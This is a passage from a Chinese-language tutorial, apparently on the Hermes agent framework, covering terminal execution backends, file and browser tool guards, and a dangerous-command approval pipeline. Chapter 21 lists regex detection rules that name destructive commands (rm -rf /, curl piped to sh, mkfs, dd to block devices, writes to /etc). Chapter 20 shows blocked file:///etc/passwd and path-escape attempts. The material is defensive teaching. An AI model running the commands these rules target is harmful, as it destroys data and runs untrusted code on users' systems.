答案：工具列表构建发生在模型请求之前，探测异常属于可选子系统故障，按不可用处理只影响这组工具是否 advertised；冒泡则会让整个回合在发请求前崩溃。mini 版 `check_status` 把异常归为 `check_fn_error:<类型>`，真实工程另有宽限窗口与探测超时兜底（依据：`mini_hermes/registry.py#L103-L109`；`tools/registry.py` 的 `_CHECK_FN_FAILURE_GRACE_SECONDS`）。

3. 一条 handler 抛异常后，回填给模型的错误文本为什么要截断到 2048 字符？

答案：异常堆栈可能很长，且重试会跨回合堆叠；有界截断保证错误体始终占固定上下文预算，日志保留更长前缀供排障。截断由分发边界统一做，handler 直接 `json.dumps({"error": ...})` 的路径还要再扫一遍 JSON 字段（依据：`tools/registry.py` `_MAX_TOOL_ERROR_CHARS` 与 `_bound_json_error_result`；mini `_bound`）。

4. 面试追问：`memory`、`session_search` 这类工具为什么不进注册表？把它们注册成普通 handler 会缺什么？

答案：它们读写 agent 自身状态（记忆库、会话检索、待办、子代理调度），需要 agent 实例上的内存对象；注册表只持有无状态 handler 引用，拿不到这些状态。进注册表的后果是 handler 拿不到记忆库与会话库，只能在调用时再从全局取，破坏多 profile、多会话隔离。真实工程在 `tools/calls.py` 用 `_AGENT_LOOP_TOOLS` 拦截，循环内联执行（依据：`tools/calls.py#L70-L71`；mini `loop.py` `_run_agent_loop_tool`）。

## 第 19 章 终端工具与七种执行后端

这一章讲 `terminal` 工具如何编排可插拔执行后端（execution backend）：真实工程围绕可插拔后端组织（`terminal_backends/backends.py` 内建 local、Docker、SSH、Daytona、Modal、Vercel Sandbox、device 七个，Singularity 等经插件目录注册）后台进程、输出截取、环境透传与沙箱生命周期，并对照案例 `demos/demo_19_execution_backends.py` 用本地与容器两个替身后端跑同一命令，比对工作目录、挂载、环境透传与截断行为。

### 一、本章目标与前置

1. 理解终端工具的编排分层：工具层只负责“选后端 → 执行 → 截断 → 留痕”，隔离强度、文件系统、网络与凭据由各后端自己负责，agent 层不感知后端差异。

2. 掌握各后端在安全边界（隔离强度）、成本（本地 vs 云沙箱）、生命周期（常驻进程、空闲回收、跨重建持久化）上的差异。

3. 看清后台进程注册表（process registry）与输出截取的职责：长输出在编排层截断后再回填，进程句柄与输出日志单独登记。

前置：第 18 章注册表与分发边界；需要先读 `mini_hermes/execution.py` 的 `ExecutionBackend` 抽象、`LocalBackend`、`FakeContainerBackend` 与 `TerminalTool`。真实源码对应 `tools/terminal_tool.py` 与 `terminal_backends/` 目录（`backends.py`、`local.py`、`docker.py`、`ssh.py`、`daytona.py`、`modal.py`、`vercel_sandbox.py`、`process_registry.py`、`env_passthrough.py`）。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 执行后端（ExecutionBackend） | 真正跑命令的环境抽象：本地 shell、容器、远端 SSH、云沙箱等，统一暴露 `run(command, cwd, env, timeout)` | `ExecutionBackend` 抽象类 |
| 终端工具（terminal tool） | 模型可调用的 `terminal` 工具，编排后端选择、超时、输出截断与执行留痕 | `TerminalTool` 编排层 |
| 后台进程注册表（process registry） | 登记后台派生进程、输出截取、终止与等待的中心表，对应真实 `terminal_backends/process_registry.py` | 真实工程进程管理 |
| 环境透传（env passthrough） | 命令执行时注入进程的环境变量与凭据文件；容器/沙箱后端通常按白名单透传，敏感变量不落进远端 | `env_passthrough.py` |
| 空闲休眠（idle reaper） | 云沙箱后端在空闲一段时间后回收实例，保留持久化文件系统，但不保证存活进程跨重建继续存在 | 沙箱生命周期 |
| 隔离强度（isolated） | 后端是否把命令限制在独立文件系统/进程/网络域内；本地后端无隔离，安全靠审批与工具策略兜底 | `Backend.isolated` 标记 |

### 三、真实源码逐段讲解

1. 终端工具是编排层，后端差异全部下沉到后端实现。 真实 `tools/terminal_tool.py` 的模块头说明：后端由配置项 `TERMINAL_ENV` 选择，覆盖本地（默认）、Docker、Modal（直连或托管网关）、Daytona、Vercel Sandbox、SSH，外加插件注册的后端（`singularity` 目录插件等）；工具层同时处理后台进程、沙箱生命周期（按任务缓存、空闲回收、退出时清理）与 sudo 口令管道。

```
# ── hermes-agent/tools/terminal_tool.py（第 1–13 行，文件共 2000 行）
#!/usr/bin/env python3
"""Terminal tool: run shell commands in the configured backend.

Backends (``TERMINAL_ENV``): local (default), docker, modal (direct or
managed gateway), daytona, vercel_sandbox, ssh, plus plugin-registered
backends (the ``singularity`` catalog plugin, ...). Handles background
processes, sandbox lifecycle (per-task cache, idle reaper, atexit teardown)
and sudo password plumbing.
Cloud-sandbox persistent filesystems preserve working state across sandbox
recreation but do NOT guarantee the same live sandbox or long-running
processes survive cleanup, idle reaping, or Hermes exit.

Companion modules (re-exported here, so ``tools.terminal_tool.<name>`` stays the
```

这里要讲清一条口径差异（文档口径 vs 锁定源码口径）：大纲与文档常并列七种后端 local、docker、ssh、daytona、modal、singularity、vercel_sandbox。锁定源码口径下，`terminal_backends/backends.py` 的内建构建表 `_ENV_BUILDERS` 是 local、docker、modal、daytona、vercel_sandbox、ssh、device 七个；`singularity` 不在内建表，属于插件目录注册的后端，未命中内建表的名字再去插件注册表查找。`mini_hermes/execution.py` 的 `BACKENDS` 教学清单把七种并列写出，便于在一张表里对照记忆。

```
# ── mini_hermes/execution.py（第 18–35 行，文件共 136 行）
BACKENDS = ("local", "docker", "ssh", "daytona", "modal", "singularity", "vercel_sandbox")


@dataclass
class ExecResult:
    command: str
    backend: str
    exit_code: int
    stdout: str
    stderr: str = ""
    cwd: str = ""
    duration_ms: int = 0
    truncated: bool = False
    env_keys: list[str] = field(default_factory=list)

    def one_line(self) -> str:
        out = self.stdout.strip().replace("\n", " | ")[:80]
        return f"[{self.backend}] exit={self.exit_code} cwd={self.cwd} out={out!r}"
```

`ExecResult` 是后端结果的统一信封：命令、后端名、退出码、stdout/stderr、工作目录、耗时、是否截断、透传的环境变量键。不管后端是本地 shell 还是云沙箱，回填给模型的都是这同一结构；`one_line()` 把 stdout 压成单行摘要，便于日志与快照比对。

2. 本地后端无隔离，安全兜底靠审批与工具策略。 `LocalBackend` 直接在本机进程树里跑命令：工作目录可配置，环境变量以本机 `os.environ` 为底叠加调用方传入项，超时按 `TimeoutExpired` 归成退出码 124。它的 `isolated = False` 是刻意标注：本地后端不做文件系统、网络或进程隔离，命令能读到本机一切可读文件，危险命令的拦截完全上移到第 21 章的审批规则与工具守卫（guards）。对照真实工程，本地后端还有本地 Python 路径注入、本地密钥交接（`local_pythonpath.py`、`local_secret_handoff.py`）与本地环境策略（`local_env_policy.py`）等加厚件，mini 版只保留进程级主干。

3. 容器后端：固定工作目录、白名单环境透传、挂载受控。 mini 的 `FakeContainerBackend` 刻画了容器后端的三条边界：工作目录固定在 `/workspace`；环境变量只透传白名单（教学替身里是 `HERMES_ENV`、`TZ`），未在名单内的变量被丢弃并记录在 `dropped` 列表；挂载由后端登记（替身里是 `host:/data → /workspace/data`）。真实 Docker 后端对应的加厚件包括挂载守卫（`docker_mount_guard.py`）、挂载归属检查（`docker_ownership.py`）、出口策略（`docker_egress.py`）与文件同步（`file_sync.py`），这些都是为了把“宿主机文件被容器读写”的面收窄到显式挂载点。

4. 编排层：选后端、截断、留痕，未配置后端返回 127 而不是抛异常。 `TerminalTool.run()` 先查后端是否已配置；没配置直接返回退出码 127 与 stderr 说明，不抛异常。拿到结果后对 stdout 做截断：未超长原样返回；超长按“60% 头部 + 尾部”切分，中间插截断标记，记录 `truncated` 标志，每条命令写进 `process_log` 供排障与回放。

```
# ── mini_hermes/execution.py（第 111–136 行，文件共 136 行）
class TerminalTool:
    """`terminal` 工具的编排层：选后端 → 执行 → 截断 → 记录。"""

    def __init__(self, backends: dict[str, ExecutionBackend] | None = None, *, max_output_chars: int = 2000):
        self.backends: dict[str, ExecutionBackend] = backends or {"local": LocalBackend()}
        self.max_output_chars = max_output_chars
        self.process_log: list[dict[str, Any]] = []

    def _truncate(self, text: str) -> tuple[str, bool]:
        if len(text) <= self.max_output_chars:
            return text, False
        head = int(self.max_output_chars * 0.6)
        tail = self.max_output_chars - head - 40
        marker = f"\n… [truncated {len(text) - head - tail} chars] …\n"
        return text[:head] + marker + text[-tail:], True

    def run(self, command: str, *, env_type: str = "local", cwd: str | None = None,
            env: dict[str, str] | None = None, timeout: float = 10.0) -> ExecResult:
        if env_type not in self.backends:
            return ExecResult(command=command, backend=env_type, exit_code=127, stdout="",
                              stderr=f"未配置后端 {env_type}")
        res = self.backends[env_type].run(command, cwd=cwd, env=env, timeout=timeout)
        res.stdout, cut = self._truncate(res.stdout)
        res.truncated = res.truncated or cut
        self.process_log.append({"command": command, "backend": env_type, "exit_code": res.exit_code, "truncated": res.truncated})
        return res
```

截断比例 60% 头 + 尾是 mini 版简化；真实工程的输出截取在 `terminal_backends/environment_output.py`、`process_registry_output_log.py` 一带，后台进程的输出按行滚动记录、前台结果再做后置处理（`terminal_tool_result.py`）。需要强调：截断发生在回填之前——长输出先被压成有界文本再进入工具结果信封，避免一条命令的日志撑爆上下文；被截掉的部分在执行日志里仍可查到。

5. 环境变量与凭据按需透传。 真实工程的凭据文件（`credential_files.py`、`terminal_backends/credential_files.py`）与环境透传（`env_passthrough.py`）遵循“按需注入”：后端配置需要什么凭据就从密钥作用域取什么，不把整个进程环境镜像进远端；插件注册的后端可自带环境提供者（`plugin_secret_env.py`）。子代理线程不继承 CLI 线程局部的审批回调，凭据解析也按同样的作用域边界走，第 23 章还会碰到子代理审批默认拒绝的问题。

6. 云沙箱后端：持久化文件系统不等于存活进程。 真实终端工具头注释明确写了一条容易误解的边界：云沙箱的持久化文件系统会在沙箱重建后保留工作状态，但不保证同一个活沙箱或长驻进程能挺过清理、空闲回收或 Hermes 退出。Daytona、Modal、Vercel Sandbox 这类后端按任务绑定沙箱（`task_id` 贯穿），空闲回收（idle reaper）与退出时 atexit 清理负责回收实例；Modal 还区分直连 SDK 与托管网关两种形态。成本上，本地与容器后端复用本机资源、接近零边际成本，但隔离边界受本机环境约束；云沙箱隔离强、可并行多实例，但按实例时长计费，空闲回收与冷启动延迟是要付的代价。

为什么这样设计 / 代价是什么。 把隔离边界交给可插拔后端，而不是在 agent 层硬编码沙箱规则，换来的是同一套工具契约可以覆盖从本机到云沙箱的一整档强度；代价是安全边界的一致性不再由框架单点保证——本地后端弱隔离必须靠审批与工具策略兜底，云沙箱后端又要面对“文件持久化但进程不存活”的语义误解。对照第 25 章：Codex CLI 一类编码终端把隔离做在操作系统级沙箱里，Hermes 把隔离来源下沉到后端选择，这是两种 Harness 路线的根本分野之一。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_19_execution_backends
```

快照 `outputs/expected/demo_19_execution_backends.txt` 的关键输出：

```
- BACKENDS: ["local", "docker", "ssh", "daytona", "modal", "singularity", "vercel_sandbox"]
- pwd: {"env_keys": ["HERMES_ENV", "TZ"], "exit": 0, "stderr": "", "stdout": "/workspace"}
- echo $HERMES_ENV: {"env_keys": ["HERMES_ENV", "TZ"], "exit": 0, "stderr": "", "stdout": "prod"}
- 被丢弃的环境变量: ['SECRET']
- 本地后端隔离: False
- 容器后端隔离: True
- 未配置后端 exit: 127
- stderr: 未配置后端 ssh
```

可以观察到：容器替身只透传白名单变量，`SECRET` 被丢弃并记录；本地后端 `isolated=False`、容器后端 `isolated=True`；未配置的 `ssh` 后端返回 127 而不是抛异常。

### 五、自测题与答案

1. 本地后端为什么标注 `isolated=False`？它的安全边界由谁兜底？

答案：本地后端直接在本机进程树跑命令，不做文件系统、网络或进程隔离，命令可读本机一切可读内容；兜底上移到审批规则、终端守卫（guards）与工具策略。mini 对照 `LocalBackend.isolated = False`，真实工程见 `terminal_tool.py` 与 `terminal_tool_guards.py`（依据：`mini_hermes/execution.py#L49-L53`）。

2. 容器后端为什么要按白名单透传环境变量，而不是把本机环境整体镜像进远端？

答案：整体镜像会把本机密钥、token 带进容器或云沙箱，扩大凭据泄露面；白名单只透传后端运行必需的变量，未在名单内的变量被丢弃并留痕。真实工程对应 `env_passthrough.py` 与凭据文件作用域，mini 替身记录 `dropped` 列表（依据：`mini_hermes/execution.py#L86-L87`）。

3. 云沙箱“持久化文件系统保留状态”和“进程跨重建存活”是一回事吗？

答案：不是。锁定源码口径：持久化文件系统在沙箱重建后保留工作状态，但不保证同一个活沙箱或长驻进程挺过清理、空闲回收或进程退出；后台进程句柄由进程注册表单独登记，回收时清理（依据：`tools/terminal_tool.py` 模块头注释；mini `process_log` 留痕）。

4. 面试追问：如果要把 Hermes 接到一个强隔离的 Linux 容器后端，框架层最少需要保证哪几条契约？

答案：统一结果信封（命令/退出码/stdout/stderr/cwd/截断标志）、按任务绑定的后端实例与超时、白名单凭据透传、后台进程登记与回收、输出在回填前截断。后端内部的挂载、网络、镜像策略由后端实现自己负责，agent 层只按契约调用（依据：`mini_hermes/execution.py` `ExecutionBackend.run` 与 `ExecResult`；真实 `terminal_backends/backends.py` 构建表）。

## 第 20 章 文件、搜索、Web、浏览器与代码执行

这一章把第 19 章的执行编排层往上，逐一铺开文件工具、Web 搜索与正文抽取、浏览器 CDP 会话与 supervisor、代码执行（PTC）四类工具的定位与边界，并对照案例 `demos/demo_20_web_browser.py` 用假文件根目录、假 CDP 页面与假搜索验证多步浏览器操作、协议拦截与结果截断。

### 一、本章目标与前置

1. 分清四类工具各自的职责面：文件工具管受限目录内读写与检索；Web 工具管搜索与正文抽取；浏览器工具管页面快照与对话框/frame 处理；代码执行工具把多步工具链折叠进一段脚本，只有 stdout 回填给模型。

2. 理解每类工具的安全边界：文件路径越界拒绝、浏览器 supervisor 只放行 http/https、代码执行跑在隔离后端里。

3. 看清输出截断在回填前发生：长正文、长脚本输出先压成有界文本再进入工具结果信封。

前置：第 18 章注册表与分发、第 19 章后端编排与截断；需要先读 `mini_hermes/execution.py` 的容器替身，以及案例 `demos/demo_20_web_browser.py` 内的 `FileTool`、`CodeExecutionTool`、`MiniBrowser` 与 `BrowserSupervisor`。真实源码对应 `tools/builtin/files/tool.py`、`tools/web_tools.py`、`tools/browser_cdp_tool.py`、`tools/browser_supervisor.py`、`tools/code_execution_tool.py`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 文件工具（file tools） | 受限根目录内的读、写、补丁、检索工具，路径越界一律拒绝 | `FileTool._resolve` |
| Web 工具（web tools） | 搜索接口与正文抽取工具，返回标题、摘要与正文片段 | 真实 `tools/web_tools.py` |
| 浏览器 supervisor | 浏览器会话的策略守卫：URL 协议白名单、对话框与 frame 处理，拦截非标协议与本地文件访问 | `BrowserSupervisor.is_allowed` |
| CDP 会话 | Chrome DevTools Protocol 协议会话，浏览器工具经它打开页面、取快照、跟随链接 | 真实 `browser_cdp_tool.py` |
| 代码执行（PTC） | Programmatic Tool Calling：模型写一段脚本调用 Hermes 工具，多步链折叠进一次推理回合，仅 stdout 回填 | `CodeExecutionTool` |
| 路径越界（path escape） | 用 `../` 或绝对路径逃出工具被授权的根目录；解析后归一化再比对根目录 | `_resolve` 守卫 |

### 三、真实源码逐段讲解

1. 文件工具：在授权根目录内读写，路径先归一化再比对。 真实文件工具包在 `tools/builtin/files/` 下：`tool.py` 是工具入口，路径解析在 `file_tools_paths`，写侧守卫在 `file_tools_write_guards`，读侧有按任务去重与循环检测（`file_tools_read_tracking`），检索在 `search.py`，二进制与抽取各有独立模块。

```
# ── hermes-agent/tools/builtin/files/tool.py（第 1–15 行，文件共 1629 行）
#!/usr/bin/env python3
"""File Tools Module - LLM agent file manipulation tools.

Companions: ``file_tools_paths`` (task-aware resolution), ``file_tools_write_guards``
(write-side guards), ``file_tools_read_tracking`` (per-task dedup / loop-detection /
staleness state).
"""

import base64
import binascii
import errno
import json
import logging
import os
import re
```

案例里的 `FileTool` 复刻了最核心的守卫：给定根目录后，把目标路径 `resolve()` 归一化，再判断是否仍在根目录内；不在根目录就抛 `PermissionError("路径越界")`。读不到文件返回 `{"ok": False, "error": "文件不存在"}`，而不是把异常冒泡——错误本身也是一条结构化工具结果。

```
# ── demos/demo_20_web_browser.py（第 21–43 行，文件共 127 行）
class FileTool:
    """最小文件读写工具：只允许在给定根目录内操作，越界路径拒绝。"""

    def __init__(self, root: Path):
        self.root = root

    def _resolve(self, rel: str) -> Path:
        target = (self.root / rel).resolve()
        if not str(target).startswith(str(self.root.resolve())):
            raise PermissionError("路径越界")
        return target

    def list_dir(self) -> list[str]:
        return sorted(p.name for p in self.root.iterdir() if p.is_file())

    def read(self, rel: str) -> dict:
        try:
            text = self._resolve(rel).read_text(encoding="utf-8")
            return {"ok": True, "name": rel, "chars": len(text), "content": text.strip()}
        except FileNotFoundError:
            return {"ok": False, "name": rel, "error": "文件不存在"}
        except PermissionError as exc:
            return {"ok": False, "name": rel, "error": str(exc)}
```

为什么要先 `resolve()` 再比对，而不是直接字符串前缀匹配？因为 `../` 穿越、符号链接、大小写与短路径都会让朴素前缀判断漏判；归一化后拿到真实路径，再与解析后的根目录比对，才能堵住逃逸。真实工程在路径解析之外还叠加写侧守卫与任务级读追踪，防止模型在循环里反复读同一个大文件。

2. Web 工具：搜索与正文抽取是两条独立链路。 真实 `tools/web_tools.py` 提供搜索与正文抽取：搜索返回标题、链接与摘要，正文抽取把页面压成可读片段。回填给模型的不是完整网页，而是截断后的片段；长页面同样走第 19 章讲的“回填前截断”。案例没有接真实搜索，而是用 `PAGES` 字典充当假站点，保证离线可复现。

3. 浏览器工具：supervisor 守协议白名单，工具产出页面快照。 真实浏览器侧由 `browser_cdp_tool.py`（CDP 页面操作）、`browser_session.py`/`browser_supervisor.py`（会话与 supervisor）、`browser_dialog_tool.py`（对话框）、`browser_url_policy.py`（URL 策略）等模块分工；supervisor 负责拦截非标协议、本地文件与越权页面，对话框与 frame 单独处理。案例替身 `MiniBrowser` 只保留最小闭环：打开页面 → 产出标题/正文/链接快照 → 跟随链接 → 记录访问历史；`BrowserSupervisor.is_allowed` 只放行 `https://` 与 `http://`，`file:///etc/passwd` 一类本地文件直接被拦。

这里要区分两类失败：supervisor 拦截（`blocked: True`，策略拒绝）与页面不存在（`blocked: False`，远端返回缺失）。案例快照里两类结果分开呈现，模型据此判断是“被策略挡住”还是“链接失效”。

4. 代码执行工具：把工具链折叠进脚本，隔离后端跑脚本。 真实 `tools/code_execution_tool.py` 是 Programmatic Tool Calling（PTC）形态：模型写一段 Python 脚本，脚本经 RPC 调用 Hermes 工具，把原本需要多轮推理的工具链折叠进一次回合；回填给模型的只有脚本 stdout。本地后端是按会话持久的内核（`code_kernel.py`，Unix 套接字，Windows 上回环 TCP）；远端后端是远程会话内核（`code_kernel_remote.py`），退化为按次传脚本、工具调用以请求文件轮询执行。环境清理、解释器与工作目录在 `code_execution_env.py`，RPC 服务在 `code_execution_rpc.py`。

案例替身 `CodeExecutionTool` 借容器后端的 `run()` 刻画 stdout/exit/stderr 契约：脚本在隔离后端执行，返回退出码与标准输出；真实工程的内核持久化与 RPC 生命周期属于加厚件，mini 版只保留结果信封。

5. 三类工具挂在同一套执行编排层之后。 案例里文件、代码执行、浏览器三类工具最终都经过 `TerminalTool` 同款后端选择与截断：`max_output_chars` 控制回填上限，超长输出标记 `truncated` 并留执行日志。危险命令另走第 21 章的审批钩子——工具分类不改变审批与拦截管线的位置，pre hook、审批、分发、post hook 的顺序对所有走注册表的工具一致。

```
# ── mini_hermes/execution.py（第 72–108 行，文件共 136 行）
class FakeContainerBackend(ExecutionBackend):
    """容器后端的确定性替身：固定 /workspace、只透传白名单环境变量、支持 4 条内建命令。"""

    name = "docker"
    isolated = True

    def __init__(self, *, workspace: str = "/workspace", env_passthrough: tuple[str, ...] = ("HERMES_ENV", "TZ"),
                 mounts: list[tuple[str, str]] | None = None):
        self.workspace = workspace
        self.env_passthrough = env_passthrough
        self.mounts = mounts or [("host:/data", "/workspace/data")]
        self.invocations: list[dict[str, Any]] = []

    def run(self, command: str, *, cwd: str | None = None, env: dict[str, str] | None = None, timeout: float = 10.0) -> ExecResult:
        passed = {k: v for k, v in (env or {}).items() if k in self.env_passthrough}
        dropped = sorted(set((env or {})) - set(passed))
        tokens = shlex.split(command)
        workdir = cwd or self.workspace
        out, err, code = "", "", 0
        if not tokens:
            code, err = 2, "empty command"
        elif tokens[0] == "pwd":
            out = workdir + "\n"
        elif tokens[0] == "echo":
            text = " ".join(tokens[1:])
            for k, v in passed.items():
                text = text.replace("$" + k, v).replace("${" + k + "}", v)
            out = text + "\n"
        elif tokens[0] == "ls":
            out = "data\n"
        elif tokens[0] == "cat" and len(tokens) > 1 and tokens[1] == "/etc/os-release":
            out = 'NAME="Hermes Fake Container"\n'
        else:
            code, err = 127, f"fake-container: command not found: {tokens[0]}"
        self.invocations.append({"command": command, "cwd": workdir, "passed": sorted(passed), "dropped": dropped})
        return ExecResult(command=command, backend=self.name, exit_code=code, stdout=out, stderr=err,
                          cwd=workdir, duration_ms=1, env_keys=sorted(passed))
```

为什么这样设计 / 代价是什么。 把浏览器、文件、代码执行各自做成带守卫的独立工具，而不是给模型一个“随便跑命令”的万能后端，换来的是每一类动作都有明确的失败模式与可观测结果；代价是工具面被拆得较细，模型需要学会选择正确工具，且 supervisor 白名单规则一旦过松（比如放行 `file://`），浏览器工具就变成本地文件读取通道。代码执行 PTC 折叠回合数的代价是脚本内部出错时，模型只能看到 stdout 与退出码，中间工具调用过程不回填，排障要靠内核日志与轨迹回放——这也是第 17 章轨迹导出存在的理由之一。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_20_web_browser
```

快照 `outputs/expected/demo_20_web_browser.txt` 的关键输出：

```
- read bom.csv: {"chars": 25, "content": "方案,单价(元/米)\nA,12.5\nB,11.8", "name": "bom.csv", "ok": true}
- 越界读取: {"error": "路径越界", "name": "../secret.csv", "ok": false}
- 编排层截断: True
- open 首页: {"links": ["https://example.com/bom/quote", "https://example.com/bom/spec"], "ok": true, "title": "线束 BOM 成本对比", "url": "https://example.com/bom"}
- 拦截 file://: {"blocked": true, "ok": false, "reason": "supervisor 拦截：仅允许 http/https", "url": "file:///etc/passwd"}
```

可以观察到：`../secret.csv` 被路径守卫拒绝；`file://` 被 supervisor 拦截并标记 `blocked: True`；长输出在编排层被截断并标记 `truncated`。

### 五、自测题与答案

1. 文件工具为什么先 `resolve()` 归一化路径再比对根目录，而不是做字符串前缀匹配？

答案：`../` 穿越、符号链接与大小写都会让朴素前缀判断漏判；归一化拿到真实路径后再与解析后的根目录比对，才能堵住逃逸。案例替身的 `PermissionError("路径越界")` 对应真实写侧/读侧守卫（依据：`demos/demo_20_web_browser.py#L27-L31`；真实 `tools/builtin/files/guards.py`）。

2. 浏览器 supervisor 拦截和页面不存在，在结果信封上怎么区分？

答案：拦截是策略拒绝，`blocked: True` 并附拦截原因；页面缺失是远端结果，`blocked: False`、`reason` 为页面不存在。模型据此区分“被策略挡住”与“链接失效”（依据：`MiniBrowser.open` 分支；快照 `demo_20_web_browser.txt` 第 4 节）。

3. PTC 代码执行为什么只回填 stdout，而不是把脚本内部的每步工具调用都回填？

答案：PTC 的目的是把多步工具链折叠进一次推理回合，中间过程留在隔离后端的内核与日志里；回填全部中间调用会抵消折叠带来的上下文与回合节省。排障靠内核日志与轨迹回放（依据：`tools/code_execution_tool.py` 模块头；mini 替身只返回 exit/stdout/stderr）。

4. 面试追问：浏览器工具的 supervisor 白名单如果放行 `file://`，会带来什么具体风险？

答案：模型（或被网页内容诱导的模型）可以经浏览器工具读取本机本地文件，绕过文件工具的根目录守卫，形成本地文件读取通道；对话框、frame 与下载目录同理需要单独守卫。因此协议白名单、URL 策略与会话边界是浏览器工具的安全主线（依据：真实 `browser_url_policy.py`、`browser_supervisor.py`；案例 `is_allowed` 只放行 http/https）。

## 第 21 章 危险命令审批与工具钩子

这一章讲工具调用的审批管线：危险命令检测 → 审批回调 → 执行，以及 pre/post 工具钩子（hook）的顺序与能力边界，并对照案例 `demos/demo_21_danger_approval.py` 验证规则命中、五种审批结局、钩子改写/拒绝、审批拒绝后不执行且结果仍按序回填。

### 一、本章目标与前置

1. 掌握审批管线的位置：pre hooks → 审批门控 → 注册表分发 → post hooks；钩子可以拒绝（deny）或改写参数（rewrite），post hook 只观察。

2. 理解危险命令规则的分层：硬模式（hardline）拦截、危险模式匹配、永久允许列表与用户拒绝规则；审批回调在无人可问时 fail-closed（默认拒绝）。

3. 看清 `check_fn` 门控如何让可选子系统不成为硬依赖，以及审批缺口在无人值守路径上的含义（衔接第 25 章）。

前置：第 18 章注册表分发、第 19 章终端后端；需要先读 `mini_hermes/approval.py` 的 `DANGER_RULES`、`ApprovalPolicy`、`HookBus` 与 `ToolPipeline`。真实源码对应 `tools/approval.py`（薄门面）、`approval/gate.py`、`approval_yolo.py`/`approval/yolo.py`、`approval_wrappers.py`、`tools/calls.py` 的 hook 发射点。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 审批策略（ApprovalPolicy） | 判定一条命令是否需要审批、由谁放行的策略：无规则放行、交互放行/拒绝、yolo 绕过、无人值守拦截、无回调拒绝等结局 | `ApprovalPolicy.check` |
| 危险规则（danger rule） | 正则模式命中的高危命令类别：递归删根、提权、管道直执行、格式化、写系统配置等 | `DANGER_RULES` |
| pre hook | 工具分发前执行的插件钩子，可返回 pass / deny / rewrite 改写参数 | `HookBus.pre` |
| post hook | 工具分发后执行的观察钩子，只能读结果，不能改回填内容 | `HookBus.post` |
| 钩子拒绝（deny） | pre hook 直接拒绝本次调用，命令不进后端，结果作为一条错误工具结果回填 | `action == "deny"` |
| fail-closed | 无人可问、无审批回调等不确定情形默认拒绝，而不是默认放行 | `unattended_blocked` |
| yolo 绕过 | 跳过审批询问直接放行，但审计账照记；对应真实 `approval/yolo.py` | `yolo_bypass` |

### 三、真实源码逐段讲解

1. 审批门面是薄壳，真正流程在 gate 包。 锁定源码口径：`tools/approval.py` 是一个 35 行左右的转发门面（shim），把 `tools.approval` 转发到 `approval.gate`；同理 `tools/approval_yolo.py` 转发到 `approval/yolo.py`，`tools/approval_wrappers.py` 转发到对应包装层。真正的会话状态、守卫入口与人类决策引擎在 `approval/gate.py`。

```
# ── hermes-agent/approval/gate.py（第 1–12 行，文件共 2000 行）
"""Dangerous command approval -- the gate flow and per-session state.

Owns the session state (approvals, yolo, gateway queues, denial breaker), the guard
entry points (``check_all_command_guards``, ``check_preconfirmed_command_guards``,
``check_execute_code_guard``, ``request_tool_approval`` / ``_run_approval_gate``) and the
shared human-decision engine behind them. Leaves: ``approval_detection`` (hardline/dangerous patterns), ``approval_context``
(contextvars, config readers), ``approval_floors`` (pre-gate blocks, allowlist match),
``approval_prompt`` (CLI prompt, plugin transports, MCP elicitation), ``approval_gateway_wait``
(blocking gateway round-trip), ``approval_smart`` (guardian LLM), ``approval_human_wait``.
Leaves read facade-owned state (``_lock``, queues, denial breaker) back through ``approval.gate`` at
call time; sibling-defined names are imported from their defining module.
"""
```

`gate.py` 头注释把职责拆得很清楚：它持有会话状态（审批记录、yolo、网关队列、拒绝熔断），守卫入口包括命令守卫、代码执行守卫、`request_tool_approval` 与 `_run_approval_gate`；危险模式检测在 `approval/detection/`，允许列表匹配在 `approval/floors.py`，CLI 提示与插件传输在 `approval/prompt.py`，网关阻塞往返在 `approval/gateway_wait.py`，智能监护人模型在 `approval/smart.py`。mini 版 `ApprovalPolicy` 只保留“规则命中 → 五种结局”的主干，把硬模式、允许列表、智能审批留作加厚件。

2. 规则分类：每条命令命中哪些高危模式，先列出来再决定问不问。 mini 规则表覆盖八类：递归删根、递归删通配/家目录、提权 `sudo`、下载管道直执行、`chmod 777`、格式化/直写块设备、关机重启、写系统配置。`classify_command` 只做模式匹配，返回命中规则列表；没有命中规则的命令直接放行，不需要问人。

```
# ── mini_hermes/approval.py（第 24–37 行，文件共 161 行）
DANGER_RULES: tuple[DangerRule, ...] = (
    DangerRule("rm_root", re.compile(r"\brm\s+(-[a-zA-Z]*r[a-zA-Z]*f?|-[a-zA-Z]*f[a-zA-Z]*r?)\s+/(\s|$|\*)"), "递归删除根目录"),
    DangerRule("rm_wildcard", re.compile(r"\brm\s+-[a-zA-Z]*r[a-zA-Z]*f?\s+(\*|~|\.\.|/home|/etc|/usr)"), "递归删除通配/系统目录"),
    DangerRule("sudo", re.compile(r"(^|[;&|]\s*)sudo\b"), "提权执行"),
    DangerRule("curl_pipe_sh", re.compile(r"\b(curl|wget)\b[^|]*\|\s*(ba|z)?sh\b"), "下载内容直接交给 shell 执行"),
    DangerRule("chmod_777", re.compile(r"\bchmod\s+(-R\s+)?0?777\b"), "放开全部权限"),
    DangerRule("mkfs", re.compile(r"\bmkfs(\.\w+)?\b|\bdd\s+if=.*of=/dev/"), "格式化/直写块设备"),
    DangerRule("power", re.compile(r"\b(shutdown|reboot|halt|poweroff)\b"), "关机/重启"),
    DangerRule("write_system", re.compile(r">\s*/etc/|tee\s+/etc/"), "写入系统配置"),
)


def classify_command(command: str) -> list[DangerRule]:
    return [rule for rule in DANGER_RULES if rule.pattern.search(command or "")]
```

真实工程的检测分层更细：硬线规则（hardline）直接拦截，危险模式走审批询问，永久允许列表（allowlist）与用户拒绝规则在门控前置层先匹配；远程 VCS 写入另有单独检测（`approval/detection/remote_vcs.py`）。规则匹配是命令文本级的，绕过手段（转义、拼接、stdin 重定向）由专门守卫补位，例如 `_check_sudo_stdin_guard` 处理 sudo 经 stdin 喂命令的情形。

3. 审批决策：有规则才问，无人可问默认拒绝。 `ApprovalPolicy.check` 按优先级归出五种结局：无规则直接放行（`no_rule`）；yolo 跳过询问但记审计（`yolo_bypass`）；非交互路径没有人可回答审批（`unattended_blocked`）；没配审批回调（`denied`，decided_by=nobody）；有回调则由回调放行或拒绝（`approved`/`denied`，decided_by=approver）。每条决策都写进 `audit` 审计账，包括 yolo 绕过条目。

